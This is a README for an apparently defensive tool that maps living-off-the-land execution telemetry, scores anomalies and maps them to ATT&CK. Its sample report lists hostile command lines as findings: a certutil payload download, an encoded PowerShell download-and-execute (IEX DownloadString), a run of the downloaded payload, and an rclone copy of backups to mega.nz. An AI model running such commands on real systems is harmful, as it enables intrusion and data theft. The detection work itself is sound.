# LotL telemetry mapper

`depdrift lotl` maps **Living-off-the-Land** execution telemetry: legitimate,
signed binaries (PowerShell, WMI, certutil, bitsadmin, curl, ssh, python, bash,
rclone, msbuild, mshta, ...) that attackers borrow instead of dropping custom
tools. The mapper learns what is normal per host/account and reports the context
that does not fit as **hypotheses for investigation**.

It is deliberately *not* a detector with verdicts, not an EDR, and not a blocker.

## What it will never do

| Guarantee | Why it matters |
| --- | --- |
| Never executes, downloads or modifies anything | It reads an export you already have. |
| Never reads, captures or prints credentials | It inspects command *shape* (flags, paths, URLs), never secret values. |
| Redacts `user:password@` in URLs | Reports and CSVs stay safe to share. |
| Strips control characters / ANSI escapes | Telemetry text cannot corrupt a terminal or a report. |
| No verdicts, scores are advisory | A human decides; the tool prioritises. |
| Only catalogued binaries are mapped | Everything else is `out_of_scope` and hidden by default. |

## Ethics and authorised use

Run this only against telemetry from systems **your organisation owns or is
explicitly authorised to monitor**. Acceptable sources include Windows Event Log
exports, Sysmon, your EDR's API/export, and endpoint logging you already operate.
Do not point it at data you have no mandate to analyse.

Findings are investigative leads. Correlate before acting: a parent process, an
account, a destination and a time window together tell a story that a single
signal cannot.

## Quick start

```bash
# Offline demo, no input required
depdrift lotl --demo

# Analyse an export and keep a machine-readable copy
depdrift lotl --events sysmon.jsonl -f json -o lotl.json

# Learn a baseline from history, then score a fresh window against it
depdrift lotl --events history.jsonl --save-baseline baseline.json
depdrift lotl --events today.jsonl --baseline-file baseline.json

# Fail a pipeline when a high-confidence finding appears
depdrift lotl --events today.jsonl --fail-on high
```

### Scoping an investigation

```bash
# One host, after a date
depdrift lotl --events estate.jsonl --baseline-file baseline.json \
  --host ws-042 --since 2026-12-01T00:00:00Z

# Several accounts and binaries (repeatable or comma-separated)
depdrift lotl --events estate.jsonl --account "CORP\jdoe,CORP\dba" \
  --binary powershell,certutil

# Tables and summary only, no per-finding detail
depdrift lotl --events estate.jsonl --brief
```

Filters scope **the analysis only**: the baseline stays estate-wide, so rarity
keeps its meaning. `--since`/`--until` use ISO-8601 timestamps and drop events
without a parseable timestamp. The report records the filter set under
`filters` and the pre-filter count under `events_scanned`; an empty result still
produces a valid report so machine consumers never read a truncated stream.

## Input formats

`--events` (or a positional path) accepts:

* a JSON array of objects;
* a JSON object with an `events` list;
* JSON Lines / NDJSON (streamed line by line, best for large exports);
* CSV with a header row;
* Windows Event Log / Sysmon XML exports (`<Event>` records with
  `<Data Name="Image">`, `<Data Name="CommandLine">`, ...); both Sysmon
  Event ID 1 and Security 4688 (`NewProcessName`, `SubjectUserName`, ...)
  field names are mapped.

Column names are matched case-insensitively and tolerate common export naming:

| Field | Accepted header names |
| --- | --- |
| timestamp | `timestamp`, `time`, `utc_time`, `eventtime`, `@timestamp` |
| host | `host`, `hostname`, `computer`, `computer_name`, `computername`, `device_name` |
| account | `account`, `user`, `username`, `user_name`, `subject_user_name`, `operator` |
| image | `image`, `image_path`, `executable`, `file`, `process_image` |
| parent | `parent_image`, `parentimage`, `parent_process`, `parent_process_name` |
| command line | `command_line`, `commandline`, `cmdline`, `command`, `process_command_line` |
| destination | `destination`, `dest`, `target`, `remote_url`, `url` |
| event id | `event_id`, `eventid` |
| source | `source`, `sensor`, `product` |

Records that are not objects are skipped. A `.jsonl` file that actually contains
an array still loads.

### XML safety

XML is a parser-attack surface, so `.xml` inputs are hardened before they reach
the parser: any `<!DOCTYPE` or `<!ENTITY` declaration is rejected (entity
expansion / billion-laughs), documents are capped at 64 MiB, and malformed XML
fails with a clear message and exit code 2. The loader is read-only and never
resolves external resources.

```bash
depdrift lotl --events sysmon-sample.xml --baseline-file baseline.json
```

## What is evaluated

Every mapped event is scored across independent signal families. Each signal
carries a MITRE ATT&CK technique so it can be pivoted into an existing workflow.

| Signal key | What it observes | ATT&CK |
| --- | --- | --- |
| `parent_anomaly` | Office/browser/other app spawning a LotL binary | binary's technique |
| `network_destination` | Outbound URL in the arguments | T1105 |
| `download_flag` | Transfer-like option without a visible URL | T1105 |
| `staging_path` | `%TEMP%`, `AppData`, `Downloads`, `/tmp` in arguments | T1105 |
| `encoding` | `-enc`, base64 blobs, `FromBase64String`, `-EncodedCommand` | T1027 |
| `credential_hint` | Credential/token phrasing (no values are read) | T1003 |
| `masquerade` | System binary running outside a system directory | T1036.005 |
| `proxy_execution` | `rundll32`/`regsvr32`/`mshta`/`msbuild` loading scripts or URLs | T1218 |
| `defense_evasion` | Log clearing, shadow copy deletion, Defender tampering | T1562.001 |
| `persistence` | Scheduled task, service, Run-key or WMI creation | T1053.005 |
| `archive_staging` | Compressed or password-protected archive creation | T1560.001 |
| `interpreter_inline` | `python -c`, `perl -e`, `node -e`, ... | T1059 |
| `download_execute` | Download piped straight into an interpreter | T1105 |
| `suspicious_destination` | Raw IP, file-sharing/tunnel host, `.onion`, odd port | T1567.002 / T1105 |
| `baseline_novel` | First time this host/account/binary is seen | - |
| `baseline_rare` | Seen exactly once in the baseline window | - |
| `parent_novel` | Known binary started by an unseen parent | - |

### Offline decode preview

When the `encoding` signal fires, each finding also carries a truncated
`decoded_preview` of the base64 blob (UTF-16LE or UTF-8, printable characters
only, first 200 characters). It is decoded as text in memory, **never executed
and never written to disk** - the analyst gets a first look at the payload
without touching it. Nothing is decoded unless encoding was already flagged.

### Score and confidence

`score` is a 0-100 advisory ranking: low 15, medium 35, high 60 per signal, with
diminishing weight for extra signals and a cap at 100. `confidence` describes how
much independent context agrees, so a single weak novelty signal never looks like
a strong case.

### Execution chains

`detect_chains` links a download event to a shell start by the same host/account
within 15 minutes (configurable in the API). Chains are listed separately in the
report as another lead, never as a conclusion.

## Baseline

A baseline records `host|account|binary` occurrence counts and
`host|account|binary|parent` pairs inside a lookback window (`--window-days`,
default 30).

* Learned from a **separate historical export** ("`--save-baseline` then
  `--baseline-file`"), rarity signals are meaningful.
* With no baseline file, one is learned from the same input and the tool prints
  a warning: rarity then means "rare within this file", not "rare for the host".
* `--no-baseline` skips baseline signals entirely.

Baseline JSON is versioned (`schema_version`) and only stores counts: no command
lines, no arguments, no personal data beyond host/account labels already present
in your telemetry.

### Merging baselines

`--baseline-file` is repeatable. Counts from several exports (sites, sensors,
weeks) are **summed, never averaged**, so a host seen once in each of three
exports is a 3-observation pair:

```bash
depdrift lotl --events today.jsonl \
  --baseline-file site-a.json --baseline-file site-b.json
```

### Baseline drift

```bash
depdrift lotl --events today.jsonl --baseline-file baseline.json \
  --compare-baseline baseline-last-week.json
```

The report gains `baseline_drift`: host/account/binary pairs that appeared or
disappeared, and parent pairs that are new. Review it before trusting a refreshed
baseline - a newly learned pair is exactly where a rarity signal silently
disappears, and a vanished pair can mean a host stopped reporting.

## Allowlist (suppress known-good context)

```json
{
  "allow": [
    {"host": "ws-042", "binary": "powershell", "parent": "services.exe"},
    {"account": "CORP\\svc-backup", "signal": "archive_staging"},
    {"host": "jump-01"}
  ]
}
```

Supported matchers: `host`, `account`, `binary`, `parent`, `signal`. A rule must
contain at least one matcher; empty rules are dropped so a malformed file can
never suppress everything. Suppressed findings are counted in the report
(`suppressed`) but not listed.

## Output formats

| Format | Use |
| --- | --- |
| `table` (default) | Human review in the terminal |
| `json` | Full report: summary, findings, techniques, chains, aggregates |
| `jsonl` | One finding per line, for streaming into a SIEM |
| `csv` | Spreadsheet/BI import; formula injection is neutralised |
| `sarif` | GitHub code scanning / any SARIF 2.1.0 consumer |
| `markdown` | Pull-request comments and issues |
| `html` | Self-contained report to share (no scripts, no external assets) |

Machine-readable formats keep **stdout clean**; the banner and status messages go
to stderr. With `-o FILE` the payload is written and stdout stays quiet.

A JSON Schema for the full report ships with the project: [`lotl.schema.json`](lotl.schema.json). Validate consumer input with any
draft-07 validator.

### Report shape (schema 1.1)

```json
{
  "tool": "depdrift lotl",
  "tool_version": "0.2.0",
  "schema_version": "1.1",
  "generated_at": "2026-12-07T12:11:03+00:00",
  "baseline_window_days": 120,
  "baseline_learned": true,
  "baseline_generated_at": "2026-11-30T00:00:00+00:00",
  "events_total": 11,
  "events_mapped": 10,
  "suppressed": 0,
  "duplicates": 0,
  "filters": {
    "since": "",
    "until": "",
    "hosts": [],
    "accounts": [],
    "binaries": []
  },
  "baseline_drift": {},
  "field_coverage": {
    "timestamp": 100.0,
    "host": 100.0,
    "account": 100.0,
    "image": 100.0,
    "parent_image": 100.0,
    "command_line": 100.0,
    "destination": 0.0
  },
  "summary": {
    "high": 2,
    "medium": 1,
    "low": 2,
    "info": 5,
    "total": 10,
    "mapped": 10
  },
  "techniques": [
    {
      "id": "T1105",
      "name": "Ingress Tool Transfer",
      "count": 4
    },
    {
      "id": "T1027",
      "name": "Obfuscated Files or Information",
      "count": 1
    },
    {
      "id": "T1059.001",
      "name": "Command and Scripting Interpreter: PowerShell",
      "count": 1
    },
    {
      "id": "T1567.002",
      "name": "Exfiltration Over Web Service: Exfiltration to Cloud Storage",
      "count": 1
    }
  ],
  "chains": [
    {
      "host": "ws-042",
      "account": "CORP\\jdoe",
      "download_at": "2026-12-01T10:02:03Z",
      "execute_at": "2026-12-01T10:03:33Z",
      "download_binary": "certutil",
      "execute_binary": "cmd",
      "gap_seconds": 90
    }
  ],
  "by_host": [
    {
      "key": "ws-042",
      "events": 10,
      "high": 2,
      "medium": 1,
      "low": 2,
      "max_score": 100,
      "avg_score": 30.5,
      "top_signal": "parent_anomaly"
    }
  ],
  "by_account": [
    {
      "key": "CORP\\jdoe",
      "events": 5,
      "high": 2,
      "medium": 0,
      "low": 1,
      "max_score": 100,
      "avg_score": 42.6,
      "top_signal": "parent_anomaly"
    },
    {
      "key": "CORP\\dba",
      "events": 2,
      "high": 0,
      "medium": 1,
      "low": 1,
      "max_score": 77,
      "avg_score": 46.0,
      "top_signal": "network_destination"
    },
    {
      "key": "CORP\\svc-patch",
      "events": 3,
      "high": 0,
      "medium": 0,
      "low": 0,
      "max_score": 0,
      "avg_score": 0.0,
      "top_signal": "context_ok"
    }
  ],
  "by_binary": [
    {
      "key": "certutil",
      "events": 1,
      "high": 1,
      "medium": 0,
      "low": 0,
      "max_score": 100,
      "avg_score": 100.0,
      "top_signal": "parent_anomaly"
    },
    {
      "key": "powershell",
      "events": 4,
      "high": 1,
      "medium": 0,
      "low": 0,
      "max_score": 98,
      "avg_score": 24.5,
      "top_signal": "parent_anomaly"
    },
    {
      "key": "rclone",
      "events": 1,
      "high": 0,
      "medium": 1,
      "low": 0,
      "max_score": 77,
      "avg_score": 77.0,
      "top_signal": "network_destination"
    },
    {
      "key": "cmd",
      "events": 3,
      "high": 0,
      "medium": 0,
      "low": 1,
      "max_score": 15,
      "avg_score": 5.0,
      "top_signal": "parent_novel"
    },
    {
      "key": "ssh",
      "events": 1,
      "high": 0,
      "medium": 0,
      "low": 1,
      "max_score": 15,
      "avg_score": 15.0,
      "top_signal": "baseline_rare"
    }
  ],
  "by_technique": [
    {
      "id": "T1105",
      "name": "Ingress Tool Transfer",
      "count": 4
    },
    {
      "id": "T1027",
      "name": "Obfuscated Files or Information",
      "count": 1
    },
    {
      "id": "T1059.001",
      "name": "Command and Scripting Interpreter: PowerShell",
      "count": 1
    },
    {
      "id": "T1567.002",
      "name": "Exfiltration Over Web Service: Exfiltration to Cloud Storage",
      "count": 1
    }
  ],
  "findings": [
    {
      "timestamp": "2026-12-01T10:02:03Z",
      "host": "ws-042",
      "account": "CORP\\jdoe",
      "binary": "certutil",
      "binary_role": "certificate/utility",
      "parent": "chrome.exe",
      "command_line": "certutil.exe -urlcache -split -f http://192.168.1.20/payload.exe %TEMP%\\payload.exe",
      "destination": "http://192.168.1.20/payload.exe",
      "score": 100,
      "severity": "high",
      "confidence": "high",
      "techniques": [
        "T1105"
      ],
      "hypothesis": "Investigate why chrome.exe (browser) started certutil. This matches the known office.exe -> powershell.exe pattern; confirm whether it is approved automation before escalating. Verify the destination is an authorised update, patch or automation endpoint. Unexpected destinations are a second-stage download hypothesis. These are reputation hints, not proof. Confirm whether the host is an approved service for this account. Novelty alone is not suspicious (new software or admin tooling). Correlate with the parent and destination signals.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "parent_anomaly",
          "label": "Unexpected parent process",
          "severity": "high",
          "detail": "parent=chrome.exe",
          "hypothesis": "Investigate why chrome.exe (browser) started certutil. This matches the known office.exe -> powershell.exe pattern; confirm whether it is approved automation before escalating.",
          "technique": "T1105"
        },
        {
          "key": "network_destination",
          "label": "Arguments contain an outbound URL",
          "severity": "medium",
          "detail": "url=http://192.168.1.20/payload.exe",
          "hypothesis": "Verify the destination is an authorised update, patch or automation endpoint. Unexpected destinations are a second-stage download hypothesis.",
          "technique": "T1105"
        },
        {
          "key": "suspicious_destination",
          "label": "Destination has weak reputation indicators",
          "severity": "medium",
          "detail": "raw IP address",
          "hypothesis": "These are reputation hints, not proof. Confirm whether the host is an approved service for this account.",
          "technique": "T1105"
        },
        {
          "key": "baseline_novel",
          "label": "First observed for this host/account/binary",
          "severity": "low",
          "detail": "no prior occurrence in baseline window",
          "hypothesis": "Novelty alone is not suspicious (new software or admin tooling). Correlate with the parent and destination signals.",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-12-01T08:12:44Z",
      "host": "ws-042",
      "account": "CORP\\jdoe",
      "binary": "powershell",
      "binary_role": "script execution",
      "parent": "winword.exe",
      "command_line": "powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAyADAALwBwACcAKQAgAA==",
      "destination": "",
      "score": 98,
      "severity": "high",
      "confidence": "high",
      "techniques": [
        "T1059.001",
        "T1027"
      ],
      "hypothesis": "Investigate why winword.exe (office application) started powershell. This matches the known office.exe -> powershell.exe pattern; confirm whether it is approved automation before escalating. Encoded commands appear in both legitimate admin tooling and attacks. Retrieve decoded content only via authorised forensic channels; never execute it. The binary is familiar for this account but this parent is new. Confirm whether the parent is expected to launch it.",
      "decoded_preview": "IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.20/p')",
      "signals": [
        {
          "key": "parent_anomaly",
          "label": "Unexpected parent process",
          "severity": "high",
          "detail": "parent=winword.exe",
          "hypothesis": "Investigate why winword.exe (office application) started powershell. This matches the known office.exe -> powershell.exe pattern; confirm whether it is approved automation before escalating.",
          "technique": "T1059.001"
        },
        {
          "key": "encoding",
          "label": "Encoded/obfuscated content indicator",
          "severity": "medium",
          "detail": "-EncodedCommand",
          "hypothesis": "Encoded commands appear in both legitimate admin tooling and attacks. Retrieve decoded content only via authorised forensic channels; never execute it.",
          "technique": "T1027"
        },
        {
          "key": "parent_novel",
          "label": "Known binary started by an unseen parent",
          "severity": "low",
          "detail": "parent=winword.exe",
          "hypothesis": "The binary is familiar for this account but this parent is new. Confirm whether the parent is expected to launch it.",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-12-01T11:15:00Z",
      "host": "ws-042",
      "account": "CORP\\dba",
      "binary": "rclone",
      "binary_role": "cloud/data sync",
      "parent": "cmd.exe",
      "command_line": "rclone.exe copy C:\\Backups https://mega.nz/team --transfers 8",
      "destination": "https://mega.nz/team",
      "score": 77,
      "severity": "medium",
      "confidence": "medium",
      "techniques": [
        "T1105",
        "T1567.002"
      ],
      "hypothesis": "Verify the destination is an authorised update, patch or automation endpoint. Unexpected destinations are a second-stage download hypothesis. These are reputation hints, not proof. Confirm whether the host is an approved service for this account. Novelty alone is not suspicious (new software or admin tooling). Correlate with the parent and destination signals.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "network_destination",
          "label": "Arguments contain an outbound URL",
          "severity": "medium",
          "detail": "url=https://mega.nz/team",
          "hypothesis": "Verify the destination is an authorised update, patch or automation endpoint. Unexpected destinations are a second-stage download hypothesis.",
          "technique": "T1105"
        },
        {
          "key": "suspicious_destination",
          "label": "Destination has weak reputation indicators",
          "severity": "medium",
          "detail": "file-sharing/tunnel host",
          "hypothesis": "These are reputation hints, not proof. Confirm whether the host is an approved service for this account.",
          "technique": "T1567.002"
        },
        {
          "key": "baseline_novel",
          "label": "First observed for this host/account/binary",
          "severity": "low",
          "detail": "no prior occurrence in baseline window",
          "hypothesis": "Novelty alone is not suspicious (new software or admin tooling). Correlate with the parent and destination signals.",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-11-25T22:00:00Z",
      "host": "ws-042",
      "account": "CORP\\dba",
      "binary": "ssh",
      "binary_role": "remote access",
      "parent": "powershell.exe",
      "command_line": "ssh.exe ops@db01 -p 22 uptime",
      "destination": "",
      "score": 15,
      "severity": "low",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "Rare use may be legitimate one-off automation. Compare with the organisation baseline before treating it as anomalous.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "baseline_rare",
          "label": "Very rare for this host/account/binary",
          "severity": "low",
          "detail": "1 prior occurrence in baseline window",
          "hypothesis": "Rare use may be legitimate one-off automation. Compare with the organisation baseline before treating it as anomalous.",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-12-01T10:03:33Z",
      "host": "ws-042",
      "account": "CORP\\jdoe",
      "binary": "cmd",
      "binary_role": "command interpreter",
      "parent": "cmd.exe",
      "command_line": "cmd.exe /c %TEMP%\\payload.exe",
      "destination": "",
      "score": 15,
      "severity": "low",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "The binary is familiar for this account but this parent is new. Confirm whether the parent is expected to launch it.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "parent_novel",
          "label": "Known binary started by an unseen parent",
          "severity": "low",
          "detail": "parent=cmd.exe",
          "hypothesis": "The binary is familiar for this account but this parent is new. Confirm whether the parent is expected to launch it.",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-11-02T09:00:00Z",
      "host": "ws-042",
      "account": "CORP\\svc-patch",
      "binary": "powershell",
      "binary_role": "script execution",
      "parent": "services.exe",
      "command_line": "powershell.exe -NoProfile -File C:\\PATCH\\patch.ps1 -Severity Critical",
      "destination": "",
      "score": 0,
      "severity": "info",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "Context observed; review for investigation.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "context_ok",
          "label": "No anomaly detected",
          "severity": "info",
          "detail": "context consistent with baseline",
          "hypothesis": "",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-11-09T09:00:00Z",
      "host": "ws-042",
      "account": "CORP\\svc-patch",
      "binary": "powershell",
      "binary_role": "script execution",
      "parent": "services.exe",
      "command_line": "powershell.exe -NoProfile -File C:\\PATCH\\patch.ps1 -Severity Critical",
      "destination": "",
      "score": 0,
      "severity": "info",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "Context observed; review for investigation.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "context_ok",
          "label": "No anomaly detected",
          "severity": "info",
          "detail": "context consistent with baseline",
          "hypothesis": "",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-11-16T09:00:00Z",
      "host": "ws-042",
      "account": "CORP\\svc-patch",
      "binary": "powershell",
      "binary_role": "script execution",
      "parent": "services.exe",
      "command_line": "powershell.exe -NoProfile -File C:\\PATCH\\patch.ps1 -Severity Critical",
      "destination": "",
      "score": 0,
      "severity": "info",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "Context observed; review for investigation.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "context_ok",
          "label": "No anomaly detected",
          "severity": "info",
          "detail": "context consistent with baseline",
          "hypothesis": "",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-11-18T14:10:00Z",
      "host": "ws-042",
      "account": "CORP\\jdoe",
      "binary": "cmd",
      "binary_role": "command interpreter",
      "parent": "explorer.exe",
      "command_line": "cmd.exe /c ipconfig /displaydns",
      "destination": "",
      "score": 0,
      "severity": "info",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "Context observed; review for investigation.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "context_ok",
          "label": "No anomaly detected",
          "severity": "info",
          "detail": "context consistent with baseline",
          "hypothesis": "",
          "technique": ""
        }
      ]
    },
    {
      "timestamp": "2026-11-19T08:05:00Z",
      "host": "ws-042",
      "account": "CORP\\jdoe",
      "binary": "cmd",
      "binary_role": "command interpreter",
      "parent": "explorer.exe",
      "command_line": "cmd.exe /c ipconfig /all",
      "destination": "",
      "score": 0,
      "severity": "info",
      "confidence": "low",
      "techniques": [],
      "hypothesis": "Context observed; review for investigation.",
      "decoded_preview": "",
      "signals": [
        {
          "key": "context_ok",
          "label": "No anomaly detected",
          "severity": "info",
          "detail": "context consistent with baseline",
          "hypothesis": "",
          "technique": ""
        }
      ]
    }
  ],
  "events_scanned": 11
}
```

Each finding carries `timestamp`, `host`, `account`, `binary`, `binary_role`,
`parent`, `command_line`, `destination`, `score`, `severity`, `confidence`,
`techniques`, `decoded_preview`, an aggregated `hypothesis`, and the
individual `signals`.

## CI gates

* `--min-score N` - exit 1 when any finding reaches N/100.
* `--fail-on {high,medium,low,info}` - exit 1 when a finding at or above that
  severity exists.

```yaml
- run: depdrift lotl --events telemetry.jsonl --baseline-file baseline.json --fail-on high
```

## Data quality

Every report includes `field_coverage`: the percentage of analysed events that
carry each field (timestamp, host, account, image, parent_image, command_line,
destination). When fewer than half of the events have a command line, the console
report warns that argument-based signals are limited - usually a sign the export
is missing the field rather than that activity is benign.

## Analysis bounds

Command lines are attacker-controlled text. The evaluator inspects at most
8,192 characters per command (`MAX_ANALYSIS_CHARS`), the full command is still
reported, and decoded previews are truncated to 200 characters. CSV cells are
accepted up to 1 MiB; larger fields raise a clean parse error instead of
consuming memory without bound.

## Limitations

* Heuristic, not exhaustive: absence of a finding is not proof of benign activity.
* Telemetry quality bounds the result; a missing parent or command line removes
  signal families rather than guessing.
* The catalog is curated but finite; pass `--include-unmapped` to review the rest.
* Scores are relative prioritisation aids. Do not automate response actions on
  them alone.
